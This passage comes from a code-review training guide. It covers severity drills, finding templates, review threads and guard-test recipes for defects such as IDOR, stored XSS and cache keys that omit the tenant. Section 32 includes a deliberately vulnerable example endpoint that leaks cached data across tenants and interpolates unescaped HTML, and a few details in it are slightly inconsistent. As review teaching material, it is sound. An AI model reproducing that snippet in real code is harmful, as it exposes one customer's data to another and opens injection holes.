- "We will add org to the key when multi-tenant hardens." The product is multi-tenant today; the diff under review is the hardening. The two-line fix does not need a milestone.

**Edge cases.**

- Per-user data inside a tenant: if the summary filters by role, team, or personal scope, the key needs the user or scope id too -- the same defect one level down.
- Locale and currency: rendered payload varies by locale/currency; either serialize neutral data and render per-request, or add locale to the key.
- Version tags: the `v3` prefix is good practice -- bump it whenever the payload shape changes, or stale deserializations become the next intermittent bug.
- Stampede: the first request per key per 300 s recomputes; if compute_summary is expensive, a per-key lock or stale-while-revalidate matters once tenants are isolated (the fix should not reintroduce the latency the cache was built to remove).
- Negative caching: caching empty results is fine, but the key must still be tenant-scoped; shared emptiness across tenants is the same leak with smaller payloads.
- Multi-level caches (in-process + Redis): every level must carry the tenant in its key; fixing one level leaves the other leaking.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 6 (security; isolation across tenants) and section 7 (performance; cache validity is a performance contract).
- `../laws/review-laws.md` Law 9 (hot path -- the cache is on the hottest read path) and Law 1 (CI passed because the fixture has one tenant; attention to fixture shape).
- `../faq/review-faq.md` Q-39 -- reviewing caching changes; Q-28 -- authorization beyond login.

## 17. Index of findings by severity and rule

| ID | Severity | Rule | One-line summary | Section |
| --- | --- | --- | --- | --- |
| F-01 | BLOCK | R-REV-24 | New endpoint fetches by ID without org scoping (IDOR). | [3](#3-f-01-missing-authorization-check-on-a-new-endpoint) |
| F-02 | WARN | R-REV-31 | Eager load dropped while adding a relation access in the loop. | [4](#4-f-02-n-1-query-introduced-by-an-eager-loading-change) |
| F-03 | WARN | R-REV-33 | Audit endpoint returns every event, no cap or cursor. | [5](#5-f-03-unbounded-result-list) |
| F-04 | BLOCK | R-REV-16 | Swallowed hook failures plus unconditional deliveredAt. | [6](#6-f-04-swallowed-exception-on-a-failure-path) |
| F-05 | WARN | R-REV-11 | Optimistic row removal with fire-and-forget revoke. | [7](#7-f-05-optimistic-ui-without-rollback) |
| F-06 | BLOCK | R-REV-15 | Trial cutoff compares server-local date against UTC date. | [8](#8-f-06-timezone-naive-date-comparison) |
| F-07 | BLOCK | R-REV-25 | Comment body piped through a safe filter with no sanitizer. | [9](#9-f-07-unescaped-user-content-in-a-template) |
| F-08 | WARN | R-REV-28 | New dependency line breaks the repo's pinning convention. | [10](#10-f-08-new-dependency-without-a-version-pin) |
| F-09 | WARN | R-REV-46 | Retry test sleeps on wall-clock guesses. | [11](#11-f-09-sleep-based-async-test) |
| F-10 | WARN | R-REV-20 | Migration downgrade is a no-op that reports success. | [12](#12-f-10-migration-without-a-rollback-path) |
| F-11 | BLOCK | R-REV-08 | Destructive cron flag defaults to on at merge. | [13](#13-f-11-feature-flag-default-on-for-a-destructive-action) |
| F-12 | WARN | R-REV-26 | 500 body returns exception text, stack, and SQL. | [14](#14-f-12-error-message-leaking-internals) |
| F-13 | BLOCK | R-REV-40 | Redesign replaces labels with placeholders. | [15](#15-f-13-accessibility-regression-missing-label) |
| F-14 | BLOCK | R-REV-24 | Cache key omits the tenant; range unvalidated. | [16](#16-f-14-cache-key-missing-the-tenant-id) |

Severity distribution: seven BLOCK, seven WARN, plus two companion NOTEs (F-02b and the placeholder nit inside F-13's reply guidance). That distribution is not a quota; it is what these fourteen defects deserve under the assignment tests. Your threads will differ.

## 18. How this library connects to the rest of the skill

- `../../collestro-review.md` -- the workflow this library executes; each finding above is step 8 of that workflow done completely.
- `../rules/review-rule-catalog.md` -- the rules cited by number, and section 12's contract that every finding block follows.
- `../laws/review-laws.md` -- the principles the severities lean on; read Law 1, 9, 10, and 14 first.
- `../rules/review-and-performance-skills.md` -- the SK-08 workflow entry and its performance counterpart, for the step-by-step versions.
- `../faq/review-faq.md` -- the process layer: what to do when the author disagrees with a severity, when the PR is enormous, or when the code is AI-generated.
- `../templates/critique-prompt-library.md` -- question banks for the UI-side review this library deliberately does not cover.

## 19. Severity calibration drills

The fourteen findings above are clear-cut because their evidence is complete. Real threads are not. This section takes seven ambiguous variants of the same defects and walks the assignment tests out loud, so the method -- not the answer -- is what transfers. For each drill: read the variant, run the three tests (merge, signature, action), then compare against the reasoning given.

**Drill 1: F-01 on a read endpoint behind a service mesh that strips tenant headers.**
The author says cross-tenant calls cannot reach the handler because the mesh rejects them. Merge test: can the defect go live? If the mesh rule is real, config-enforced, and applies to every ingress, the handler-level defect has a compensating control -- the merge test softens. Signature test: would you sign "authorization is enforced in mesh config, not in code"? Some platforms genuinely run this way, with the mesh as the documented boundary. Action test: something still must happen -- either the scoping predicate, or the mesh rule plus an architecture-decision record naming the boundary. Verdict: WARN with the ADR required; BLOCK if no one can produce the mesh rule. The finding's severity moved because the evidence moved, not because the author argued.

**Drill 2: F-02 where the product cap is being raised in the same PR.**
The diff both drops the eager load and raises the page limit from 50 to 200. The bounded-N+1 argument dies in the same diff that removes the bound. Merge test unchanged (still a live regression); signature test now worse (four-fold at 200 rows); the author cannot cite the cap that their own change removes. Verdict: BLOCK on a hot path, or WARN with an immediate ticket if the desk can show the list is cold. If the cap raise is the point of the PR, the query shape review is not optional -- it is the change's main risk.

**Drill 3: F-04 where the swallowed failure is a best-effort analytics ping.**
Same shape -- try/catch, debug log, carry on -- but the contract is "we try once, nobody depends on this". Merge test: is a lost ping a defect? Under the stated contract, no. Signature test: accepting "best-effort pings may vanish silently" in writing is routine. Action test: the state that lies (`deliveredAt`) has no analytics equivalent, but the debug log still hides the failure rate. Verdict: NOTE or low WARN -- rename the log to info, add a counter, and move on. The lesson: severity follows the contract the code claims, which is why reading the requirement first (R-REV-01) is what makes calibration possible at all.

**Drill 4: F-06 where the product is single-country and the server timezone is contractual.**
A deployment manifest pins TZ, the pricing page says "local time", and tests pin the timezone. Merge test: the comparison is still between two calendars, but a pinned, versioned, tested environment makes the failure non-live. Verdict: WARN at most -- and the fix is still "one clock, stored boundaries", because the pin is a deployment detail one migration away from breaking. If the pin is absent and only folklore, revert to BLOCK: ambient environment dependence is the defect.

**Drill 5: F-07 in an internal admin tool where all writers are staff.**
Merge test: the XSS is live for staff viewing staff content. Signature test: a compromised staff account is rarer but is precisely the scenario admin panels exist to contain; stored XSS in an admin panel is how one phishing victim becomes a tenant-wide incident. Verdict: BLOCK unchanged. Author convenience arguments ("sanitizing breaks our internal markup") change the fix (allowlist what you need), not the label.

**Drill 6: F-10 where the migration is on a greenfield table with no rows.**
Upgrade creates a table; downgrade drops it; nothing can collide and nothing is lost. The no-op downgrade on a table that did not exist yesterday destroys no escape path. Verdict: the finding does not exist -- at most a NOTE if the empty downgrade deviates from repo convention. This drill is the calibration trap worth naming: rules like "migrations need rollbacks" encode a reason, and when the reason is absent, the rule's weight is absent. Say why in the thread, in one sentence, so the next reader does not re-litigate it.

**Drill 7: F-12 where the endpoint is behind SSO and the client is the admin SPA only.**
Merge test: the disclosure is live but the audience is staff with valid sessions. Signature test: screenshots and browser extensions still leak, and the request-id pattern costs nothing. Verdict: WARN with the same fix, disposition recorded. The pattern across drills 5 and 7: internal surfaces soften severities one notch, never to NOTE, because the boundary between internal and public is the first thing that erodes.

**What the drills teach, in one paragraph each:**

- Compensation controls move severities when they are real, versioned, and documented. "It cannot happen because of X" is evidence only when X is produced, named, and owned.
- Bounds move severities. A defect multiplied by a constant the author controls is a different finding than the same defect multiplied by a constant the diff itself removes.
- Contracts move severities. Read the requirement first; a finding without a claimed contract behind it is taste, and taste is a NOTE.
- Environment pins move severities when they exist as artifacts, not as memories.
- Internal-versus-public is a one-notch dial, with the request-id pattern as the cheap universal fix.

## 20. Defect class quick reference

The fourteen findings cluster into defect classes that recur across codebases. The table maps each class to where it hides in a small diff and the guard that catches it forever. Use it as a scan list during review; use the linked finding as the worked example.

| Class | Where it hides in a small diff | Worked example | Guard that makes it stick |
| --- | --- | --- | --- |
| Object-level authorization | A new "get by id" handler next to a scoped list handler. | F-01, F-14 | One denial test per resource family, generated from the route table. |
| Query-shape regressions | A queryset moved into a helper; a relation access added in a loop. | F-02 | Query-count assertion on the list test. |
| Unbounded contracts | An endpoint built "for the FE, just this once". | F-03 | Server-side cap plus paged fixture in the contract test. |
| Failure-path erosion | A try/catch added for resilience that also erases a state marker. | F-04 | Test that the failure leaves the completion marker unset. |
| Client/server state splits | Optimistic updates that skip the await. | F-05 | Mocked-failure test asserting the rollback path. |
| Clock and calendar bugs | A "readable" comparison replacing a timestamp comparison. | F-06 | Tests pinned to a non-UTC TZ. |
| Output encoding bypasses | An escape bypass adopted to enable a renderer. | F-07 | Payload test plus a lint rule on the bypass keyword. |
| Supply-chain drift | A dependency line that breaks the pinning convention. | F-08 | CI diff check: dependency line without lock change fails. |
| Timing-dependent tests | Sleeps standing in for observables. | F-09 | Lint rule or review checklist line; waitFor as house style. |
| Runbook lies | An empty downgrade or an unrehearsed rollback step. | F-10 | Migration checklist item: rehearsed or declared one-way. |
| Gates that ship behavior | Flags defaulting on for crons and destructive actions. | F-11 | Default-off convention plus dry-run logging. |
| Disclosure channels | Error handlers "made helpful". | F-12 | Test asserting error bodies contain no detail keys. |
| Missing accessible names | Redesigns that swap labels for placeholders. | F-13 | axe rule in component tests. |
| Shared cache identities | Keys built from request params without the tenant. | F-14 | Two-tenant contract test on every cached endpoint. |

Three scanning habits make the table useful mid-review:

1. Read the diff for what it removes, not only what it adds. Half of these classes (F-02, F-13) are regressions triggered by deletion.
2. Read the diff for what changed semantically without changing syntactically. F-04's tail is unchanged context; its meaning flipped.
3. Ask what the test fixture cannot show. CI green is evidence about the fixture, not about production (F-02, F-06, F-14 all hid behind that gap).

## 21. Closing a multi-finding thread

A real review rarely carries one finding. The two-finding threads above (F-02 with its companion nit; F-07 sweeping a repo pattern) model the mechanics; this section spells them out.

**Ordering.** Post findings in severity order, BLOCKs first, each with its own ID. The author triages the same way; a thread that buries a BLOCK under eleven nits has published a blocker as a footnote (Law 11).

**Companions.** A nit on the same hunk gets its own ID and the Nit framing, and never rides a BLOCK's severity. When the BLOCK is fixed, the nit is still auditable as what it is.

**Dispositions.** Every BLOCK resolves before merge. Every WARN ends with one of the three dispositions -- fixed, accepted in writing, or ticketed with owner and date. The author's closing comment lists them; the reviewer confirms the list matches the thread (R-REV-58, R-REV-60). One line per finding is enough:

```text
Dispositions at merge:
 F-01 fixed (9c41f2e)      F-03 fixed server-side (12a4c09)
 F-02 fixed (77b0d1e)      F-02b ticketed (API-294)
 F-04 fixed (1f77b30)      F-12 accepted in writing: internal-only
                           surface, request-id body shipped, owner
                           @ana, revisit at public exposure
```

**Re-review.** The delta pass covers the fix commits, the new tests, and every hunk the reviewer commented on. State the delta: "re-reviewed three commits and the credit-notes sweep; F-01 and F-04 resolved; no new findings." A silent force-push between passes voids the arithmetic (R-REV-59).

**Sweeps.** When one finding generalizes (F-07's other `| safe` uses, F-01's credit-notes sibling), the sweep belongs in the same PR when it is small and in a linked ticket when it is not. The thread states which it was, so the next reviewer does not search the repo from scratch.

**When the thread stalls.** A BLOCK stalls the merge, not the relationship: restate the finding once with the evidence, offer the call, and if there is still no movement, escalate to the code owner per the team's process. A WARN that stalls converts to a ticketed disposition -- a dated follow-up beats an unbounded argument.

**Approval.** Approve when every BLOCK is resolved and every WARN has its disposition -- "approve with comments" is that state, and "request changes" is the state before it. Approval is the reviewer's signature on the dispositions list; that is the whole contract (Law 10).

## 22. Reading order by PR type

Match the entry you read before the review to the risk profile of the diff in front of you. One entry, read properly, beats five skimmed.

| The PR touches | Read first | Why |
| --- | --- | --- |
| A new endpoint or route | F-01, then F-03 | The two shapes new surfaces get wrong first: who can call it, and how much it returns. |
| A serializer or view-model loop | F-02 | The eager-load regression is the most common small-diff performance defect. |
| Error handling or a job retry path | F-04, then F-12 | Resilience changes are where failure paths get erased and disclosures get added. |
| Anything mutating client state on a click | F-05 | Optimistic updates without rollback lie to users on failure. |
| Dates, billing, scheduling | F-06 | Clock comparisons are silent, geographic, and CI-invisible. |
| Templates, markdown, rich text | F-07 | Escape bypasses arrive as one-token diffs. |
| Dependency manifests | F-08 | One unpinned line breaks reproducibility for the whole image. |
| Tests, especially async ones | F-09 | Timing-guess tests fail both ways and train re-run-until-green. |
| Schema migrations | F-10 | The runbook is part of the change. |
| Feature flags on cron or destructive paths | F-11 | Default-on is release-by-merge. |
| Caching layers | F-14 | Shared keys are cross-tenant leaks with a TTL. |
| Forms, settings, any input | F-13 | The accessible name is the first casualty of a redesign. |

For a PR spanning several rows, read the top two rows only and run the rest as scan patterns from section 20's table. Reviewer attention is the scarcest resource in the process (Law 13); the reading order exists to spend it where the diff's shape says risk lives.

## 23. Frequently confused severity pairs

These pairs are the calibration calls reviewers get wrong most often. Each pair states the distinguishing question and the default when the evidence is thin.

**Pair 1: BLOCK or WARN for a security gap.**
Distinguishing question: does the exposure start at merge without any further action, config, or rollout? If yes, BLOCK (F-01, F-07, F-14). If the exposure needs an environment change, a flag flip, or a threshold to be crossed first, WARN with the disposition naming the tripwire. Default when thin: BLOCK -- raising a WARN to BLOCK costs a sentence; lowering a BLOCK to WARN costs an incident.

**Pair 2: WARN or NOTE for a performance smell.**
Distinguishing question: is there a measurement or a bound that makes the risk concrete? WARN carries numbers (F-02's 38 ms to 210 ms); NOTE is for shape observations on cold paths ("this loop would be a problem if the cap grew"). Default when thin: ask for the measurement in the finding's Fix field rather than guessing the label. A performance NOTE that says "measure before merge" is legitimate; a performance NOTE that shrugs is not.

**Pair 3: BLOCK or WARN for a missing test.**
Distinguishing question: does the diff change behavior that a regression test could pin? A bug fix without its regression test is BLOCK (Law 8). A refactor whose behavior is unchanged and whose existing tests still pass is at most WARN. Default: check whether the existing suite would catch a revert of the change -- if no test would go red, the change's claims are unpinned.

**Pair 4: WARN or NOTE for style.**
Formatting a machine can fix is a NOTE at most and usually silence (Law 7). Style that carries meaning -- naming that contradicts the code's behavior, a convention the diff breaks where the convention is enforced -- is WARN when the contradiction can mislead the next reader. F-08's unpinned line looks like style and is not: reproducibility is a contract, not a preference. The test: could a reasonable reviewer explain the harm in one sentence without invoking taste? If not, NOTE or omit.

**Pair 5: one finding or two.**
F-14 carries two defects (missing tenant, unvalidated range) in one block because they share a mechanism and a fix. A BLOCK and an unrelated WARN on the same line are two findings with two IDs. The contract's rule: one defect, one ID; merge findings only when the Fix field is genuinely the same fix.

## 24. Anti-examples: three broken findings and their repairs

Broken findings are more instructive than good ones because the repair is visible. Three real shapes, each repaired into the contract.

**Anti-example 1: the verdict without a location.**

```text
This is insecure. Authorization should be checked. Please fix
before merging -- this kind of thing is how breaches happen.
```

Repair: no path, no line, no evidence, no direction -- the author must re-derive the finding, and the thread records nothing a next reviewer can verify. In contract form:

```text
[F-021] BLOCK (R-REV-24)
Where: src/api/invoices.py:48 - invoice_detail()
Why:   fetched by ID with no org scoping; any logged-in user can
       read foreign invoices (see F-01 in
       examples/review-findings-library.md for the full trace).
Fix:   bind org_id from the session; add the foreign-ID 404 test.
```

The repair costs four lines and changes the outcome: the author fixes instead of defends.

**Anti-example 2: the BLOCK disguised as a question.**

```text
Quick question -- are we sure we want to pipe user content
through | safe here? Just thinking out loud, probably fine?
```

Repair: the question form is legitimate when the reviewer genuinely lacks evidence (Law 5), but this reviewer has the evidence: no sanitizer in the pipeline, public writers. The hedged phrasing tells the author it is optional; severity labels exist so that nothing live-and-blocking reads as optional. In contract form it is F-07 exactly, BLOCK, with the payload as evidence. If the reviewer truly is unsure whether a sanitizer exists upstream, the honest form is: "Where does comment.body get sanitized? I could not find it; if it does not, this is a stored-XSS BLOCK."

**Anti-example 3: the nit avalanche.**

```text
- camelCase here?
- could be a const?
- blank line missing above the import
- I usually put tests in a folder named __tests__
- this var name is a bit short
- trailing comma?
(six unlabeled comments, the one real blocker buried fourth)
```

Repair: five of the six are machine-fixable or noise (Law 7); unlabeled, they bury the blocker and teach the author to skim. The repaired thread posts the BLOCK with its ID first, collapses the rest into one labeled NOTE:

```text
[F-043] BLOCK (R-REV-16)
Where: src/jobs/shipment_dispatch.js:42 - deliver()
Why:   swallowed failures plus unconditional deliveredAt marks
       undelivered shipments delivered (F-04 pattern).
Fix:   per-hook status; write deliveredAt only on full success.

[F-044] NOTE
Nit:  formatting items above (const, comma, blank line) are
      auto-fixable -- running the repo formatter covers them;
      the tests-folder convention is team-level, not for this PR.
```

The pattern in all three repairs: the contract's fields are not bureaucracy -- each field is the difference between a thread that fixes the code and a thread that merely vents at it.

## 25. Extending this library: entry template and acceptance checklist

New entries keep the library useful; they keep it useful only if they hold to the same shape. The template is the fourteen sections above boiled down:

```text
## N. F-XX <title naming the defect class>

**Scenario.** 3-6 lines: repo, PR title, the author's stated
intent, and what the reviewer knew at review time.

**The diff.** A fenced diff, 10-25 lines, small on purpose.
Show the unchanged context lines whose MEANING changed.

**The finding.** The contract block: ID, severity, rule ref,
Where, Why (consequence + evidence), Fix (direction + cost).

**Why this severity.** The three assignment tests applied out
loud, plus "why not" for each neighboring label.

**What a good author reply looks like.** A fenced reply that
fixes, guards with a test, and closes with dispositions --
followed by 2-4 lines on why it closes fast.

**If the author pushes back.** 2-4 rebuttals with the
evidence-based answer for each.

**Edge cases.** 4-6 bullets where severity or fix changes.

**Where to read more.** Relative links: the rule group, the
laws, the FAQ entry.
```

Acceptance checklist for a new entry:

- [ ] The diff is small enough that the defect is plausibly missable -- the entry's value is the miss, not the disaster.
- [ ] The finding block parses with the catalog's machine pattern and follows section 12's field order exactly.
- [ ] The severity section argues from the three tests, not from consequence adjectives.
- [ ] The good reply fixes at the layer the finding points at and adds a guard, not just a patch.
- [ ] The pushback section answers the rebuttal the author would actually make, in their words.
- [ ] No UX-law or rule text is restated -- links only; the catalog and laws stay authoritative.
- [ ] The entry is ASCII-safe and copy-paste stable.
- [ ] The defect class does not duplicate an existing entry; if it extends one (F-14 extends F-01), it says so.

One entry per defect class, added when the team actually ships that class twice. A library that grows by quota becomes a textbook; one that grows by incident becomes a weapon.

## 26. Colophon

Fourteen findings, seven drills, one format. The scenarios are fictional but assembled from the recurring shapes of real review defects; any resemblance to a specific merged PR is the point -- these classes are everywhere, and each is cheap to catch with the contract in hand.

The layering rule of this skill holds here one last time: the workflow in `../../collestro-review.md` says what step comes next; `../laws/review-laws.md` says why the step matters; `../rules/review-rule-catalog.md` says what to check and how; the scenario files say what users experience; and this file says what the whole stack looks like when it lands on a real diff. Read forward for craft, read backward for calibration, and when a thread in your own repo looks like one of these fourteen, you already know how it ends.

## 27. Worked micro-threads: the exchanges around findings

The finding block is only half the review; the exchange around it decides whether the fix lands. Three short threads from the entries above, replayed with the moves labeled.

**Thread A: ask first, then assert (F-01's gateway variant).**

```text
Reviewer:
  Before I post a finding on the detail endpoint -- does the
  service mesh enforce org headers on this route group? I see
  a rule file for the public ingress, but nothing for the
  internal one (mesh/config/ingress-internal.yaml, no match
  on /api/v2/invoices).

Author:
  Good catch, the internal ingress never got the rule. I
  always assumed it did.

Reviewer:
  Then here it is as a finding rather than a question --
  [F-01] BLOCK ... (the contract block, unchanged from
  section 3, plus one sentence naming the missing mesh rule
  as the compensating-control gap).

Author:
  Fixed in code (scoped query) and added the mesh rule for
  the internal ingress so defense is layered.
```

The move sequence: question with evidence attached, author's answer becomes the evidence, question upgrades to a labeled finding. Nothing was asserted that the author had to defend; nothing was rubber-stamped either.

**Thread B: disagreement on severity, resolved by test, not by volume.**

```text
Author (on F-06):
  I think this is WARN, not BLOCK -- we deploy in UTC and
  always have.

Reviewer:
  Where is that pinned? I checked: the deploy manifest has no
  TZ, the base image inherits host locale, and CI runs UTC by
  accident of the runner image, not by contract. If there is
  a pin somewhere, point me at it and I will downgrade with
  the disposition naming it.

Author:
  ...there isn't. Keeping BLOCK, fix incoming.
```

The move: the reviewer does not argue mood, they ask for the artifact that would justify the lower label. Severity follows evidence; when the artifact is absent, the higher label stands, and the offer to downgrade keeps the exchange from being positional.

**Thread C: the sweep that turns one finding into a class.**

```text
Reviewer (on F-07):
  Fixed the template, but before I approve: the same | safe
  pattern is in two email templates. Want me to post them as
  separate findings, or fold them into F-07's sweep?

Author:
  Same fix, one commit -- folded. F-07's fix commit covers
  all three; the email ones needed a markdown renderer added
  to the mailer, which the commit includes.

Reviewer:
  Delta pass: three templates plus the mailer commit and the
  payload tests. F-07 resolved across all surfaces. Approving.
```

The move: the reviewer offers the choice, the author takes responsibility for the sweep, the reviewer verifies the delta. The thread records one finding, three fixed surfaces, and a clean disposition -- exactly what R-REV-58 and R-REV-60 want on file.

## 28. Fixture blind spots: a five-minute self-check

Three of the fourteen findings (F-02, F-06, F-14) shipped with green CI because the fixture could not express the failure. Before approving any change whose risk depends on scale, geography, or tenancy, spend five minutes on this check:

- What does the fixture contain? Count the rows in the seeded dataset, the tenants, the timezones, and the locales the test database actually exercises. One tenant, six tickets, UTC-only, en-US is the most common fixture shape in the wild -- and the exact shape that hides F-02, F-06, and F-14.
- Which findings in this library would pass against that fixture? Run the list: capped endpoints with six rows, trial cutoffs in UTC, cache keys with one org, sleep tests on an idle runner, error bodies under no fuzzing. If several would pass, the suite's green is weak evidence, and the review should say so explicitly rather than inherit it.
- What single fixture change would surface the class? Production-shaped row counts, a second tenant, a pinned non-UTC timezone, a fuzzed error path. Each is an afternoon of work that permanently removes a blind spot class.
- Where should the guard live? Query-count assertions in the test, timezone-pinned tests, two-tenant contract tests, axe rules in component tests -- the entries above name the guard for each class. A guard in CI beats a reviewer's memory in every case that matters.

The output of the self-check is one sentence in the review thread: "CI green is weak evidence here because the fixture holds one tenant and six rows; I verified the query shape and the key composition manually, and recommend the two-tenant contract test as follow-up OPS-3xx." That sentence is the difference between a review that rubber-stamps green and a review that knows why green was not enough.

## 29. Glossary

Terms used throughout this library, with the meaning they carry here.

- **Assignment tests.** The three ordered tests from `../rules/review-rule-catalog.md` section 2 -- merge, signature, action -- that assign a severity label. Every "Why this severity" section in this file runs them in that order.
- **Companion nit.** A NOTE finding on the same hunk as a BLOCK or WARN, carrying its own ID and the Nit framing. It never inherits the main finding's severity (F-02b is the model).
- **Compensating control.** A mechanism outside the changed code (mesh rule, gateway config, network policy) that the author claims neutralizes a defect. It moves severity only when it is produced, versioned, and owned (drill 1).
- **Contract block.** The four-content-field finding shape: ID, severity, Where, Why, Fix. The machine-readable pattern lives in catalog section 12.
- **Delta pass.** The re-review after a revision covering the fix commits, new tests, and every commented hunk (R-REV-59). Thread C replays one.
- **Disposition.** The recorded outcome of a WARN: fixed, accepted in writing by the risk owner, or ticketed with owner and date (R-REV-58). Silence is not a disposition.
- **Guard test.** The test added with the fix that makes the defect class fail CI if reintroduced. Every "good author reply" in this file includes one.
- **Merge test.** The first assignment test: would the defect be live in production at merge if unresolved?
- **Sweep.** Extending one finding's fix to the sibling surfaces carrying the same defect (F-07's other `| safe` uses). Sweeps are stated in the thread so the next reviewer does not re-derive them.
- **Signature test.** The second assignment test: would you accept this risk in writing, with your name on it, in the postmortem?
- **Action test.** The third assignment test: does the author need to do anything? Nothing-to-do findings are NOTEs and carry the Nit framing or informational intent.

The glossary is deliberately short. If a term you need is missing, the authoritative definitions live in `../rules/review-rule-catalog.md` and `../laws/review-laws.md`; this file borrows their meanings and does not mint its own.

## 30. The author's side: using this library before requesting review

Seven of the fourteen findings would have been caught by a fifteen-minute author pass before the review request went out. That pass is cheaper than the thread, and it changes the review's tone: the reviewer spends attention on the defects the author could not see, instead of the ones they did not look for.

**The pre-flight pass, in order:**

1. Run the diff against section 20's table. Two minutes: scan for the fourteen hiding places -- new routes, loops that grew a dot-access, try/catch additions, awaits removed, comparisons made "readable", escape filters, manifest lines, sleeps in tests, empty downgrades, default-on flags, error bodies, placeholder-only fields, new cache keys. Most diffs touch zero of these; the pass proves it.
2. Re-read the unchanged context. One minute: what did the diff flip semantically without touching? F-04's tail update is the canonical case -- the author's diff showed robustness work, the meaning was contract destruction.
3. Check the fixture claim. One minute: does CI's green actually cover the change's risk (tenants, timezones, scale), or is it green about the fixture? Section 28's self-check, compressed.
4. State the contracts. Two minutes: in the PR description, name the contracts the diff touches -- who can call the endpoint, how much it may return, what marks it done, what the flag defaults to. Findings shrink to confirmations when the description already names the boundary.
5. Add the guard you already know. Five minutes: the query-count assertion, the timezone-pinned test, the two-tenant contract test, the axe rule. One guard per PR, whatever the diff touched.

The pass is not self-review theater; it is the difference F-01's author reply demonstrates. The author who sweeps the credit-notes sibling in the fix commit did the reviewer's next hour of work in one grep.

**What to do when the pass finds something:** fix it before requesting review, or say it in the description ("known gap: the export path is uncapped, ticketed OPS-331, not part of this PR"). A named gap is a reviewed decision; an unnamed one is a finding waiting for a thread.

## 31. Metrics for the library itself

The library is a living instrument; three counters tell the team whether it is working and where it needs new entries.

**Counter 1: hit rate.** For each quarter, how many review threads reference a finding by ID pattern ("same shape as F-04")? A rising hit rate means the classes match the codebase's actual defect flow. A flat one means the entries are being read for onboarding only -- fine, but then the onboarding use should be explicit, and the missing classes are invisible, which is the dangerous state.

**Counter 2: severity agreement.** Sample ten threads per quarter and re-run the assignment tests independently: how often does a second reviewer reach the same label? Below roughly eighty percent agreement means calibration is drifting, and section 23's pairs are the place to drill. The drills exist because severity is a skill, not a lookup table.

**Counter 3: guard survival.** Each entry's "good author reply" ships a guard test. Count, per quarter, how many of those guards are still in CI and still guarding -- deleted or skipped guards are how libraries become folklore. A guard that a later PR deleted deserves a thread that cites the original finding ID; the IDs in this file are stable precisely so they can be cited across years, not just across a sprint.

The metrics need no dashboard: a maintainer, a spreadsheet, and one hour per quarter. What they buy is the feedback loop the laws call out in Law 1 -- the team learning where its own defects actually live, from its own merged history, in its own vocabulary.

## 32. Case study: one PR, four findings

The fourteen entries isolate one defect each. Real diffs blend them. Here is one composite PR -- "Add org-wide usage report download" -- reviewed end to end, showing how the entries chain.

**The diff, compressed.** A new endpoint builds a CSV of last-90-days usage per org, caches the computation, mails the link, and adds a button to the reports page:

```python
@router.get("/api/v2/usage-report")
@require_login
async def usage_report(request):
    key = f"usage:v1:{request.query_params.get('month')}"
    rows = cache.get(key)
    if rows is None:
        rows = await compute_usage(request.org)          # (1)
        cache.set(key, rows, ttl=3600)
    buf = csv_bytes(rows)
    url = await storage.put(buf, f"reports/{uuid4()}.csv")
    await mail.send(to=request.user.email, template="report_ready",
                    body=f"<p>Your report: <a href='{url}'>download</a></p>")
    return {"url": url}
```

Plus a template button rendered as `<button onclick='downloadReport()'>` and a test asserting `await sleep(300)` before checking the mail spy.

**The four findings, in severity order.**

- **[F-201] BLOCK (R-REV-24).** The cache key omits the org (F-14's exact defect): every tenant requesting the same month gets the first requester's usage data from the cache. Fix: org id in the key, month validated against an allowlist.
- **[F-202] BLOCK (R-REV-25).** The mail body interpolates the storage URL unescaped into HTML (F-07's mechanism, new surface); and `compute_usage` is a hot aggregate now cached wrongly. The mail fix is one escaping call; the finding pairs it with a payload test.
- **[F-203] WARN (R-REV-31).** `compute_usage` iterates per-day queries inside a loop over the org's projects (F-02's shape) -- the cache masks it per month, but the first request per month pays it, and exports stack with report volume. Fix: one aggregate query or a batched fill; measurement attached.
- **[F-204] WARN (R-REV-46).** The mail-send test sleeps 300 ms then asserts the spy (F-09's shape). Fix: await the mailer's observable completion or use fake timers.

Plus one companion NOTE: the button uses `onclick`, and the accessible name discussion (F-13's class) -- in this composite, the button at least has text content, so it is a NOTE about keyboard handler pairing, not a BLOCK.

**The thread mechanics, compressed.** Reviewer posts four findings in severity order, each in the contract block, each citing the library entry as precedent ("same shape as F-14"). Author replies in one comment with per-finding fixes and a dispositions list: F-201 fixed, F-202 fixed, F-203 fixed with the batched fill (measurement in commit message), F-204 fixed with fake timers, NOTE fixed while touching the template. Reviewer's delta pass covers four files plus the new tests; approval follows; the merge record lists four fixes and one NOTE resolved.

**What the composite teaches.** The entries are not a taxonomy to file defects into after the fact; they are a scan list to run while reading. The reviewer who ran section 20's table on this diff would have caught all four shapes on the first read: new route (F-01/F-03 family), new cache key (F-14), interpolated HTML (F-07), loop aggregate (F-02), sleep test (F-09), template button (F-13 family). Six patterns, ten minutes, four findings, no second round. That is the library's whole job: the second read should never be where the defects are.

## 33. Finding-to-guard conversion recipes

Every entry's good reply ships a guard test. This section writes the guards out, so "add a test" becomes copy-adaptable recipes. Seven classes, one recipe each, in the test style the entries use.

**Recipe 1: denial test for object-level authorization (F-01, F-14).**

```python
def test_invoice_detail_foreign_org_is_404(client, org_a_user, invoice_in_org_b):
    resp = client.get(f"/api/v2/invoices/{invoice_in_org_b.id}")
    assert resp.status_code == 404
    audit = client.get("/api/v2/audit-events?q=invoice.detail")
    assert invoice_in_org_b.id not in resp.text
```

Shape: authenticate as tenant A, request a known resource of tenant B, assert 404 and no leakage. Generate one per route family from the route table; the generation script is the real guard.

**Recipe 2: query-count assertion (F-02).**

```python
def test_ticket_list_query_count(client, factory_50_tickets):
    with assert_queries(2):  # 1 tickets + 1 requesters join
        resp = client.get("/api/v2/tickets")
    assert resp.status_code == 200
```

Shape: factory at production page size, assert the exact count or a ceiling. The count assertion documents the intended shape; anyone dropping the eager load fails CI with a message that says "51 > 2".

**Recipe 3: unbounded-response ceiling (F-03).**

```python
def test_audit_events_page_is_bounded(client, factory_5000_events):
    resp = client.get("/api/v2/audit-events")
    body = resp.json()
    assert len(body["rows"]) <= 200
    assert body.get("truncated") in (True, False)
    assert "next_cursor" in body
```

Shape: seed far past the cap, assert the cap held and the cursor contract exists. The seed is the point: a 10-row fixture passes any cap.

**Recipe 4: failure-path state test (F-04, F-05).**

```javascript
it("does not mark delivered when a hook fails", async () => {
  server.use(http.post("*/hooks/1", () => HttpResponse.json({}, { status: 503 })));
  await deliver(shipmentWithHooks([1]));
  const row = await db.shipment.findUnique({ where: { id: shipment.id } });
  expect(row.deliveredAt).toBeNull();
  expect(row.hookResults[0].status).toBe("failed");
});
```

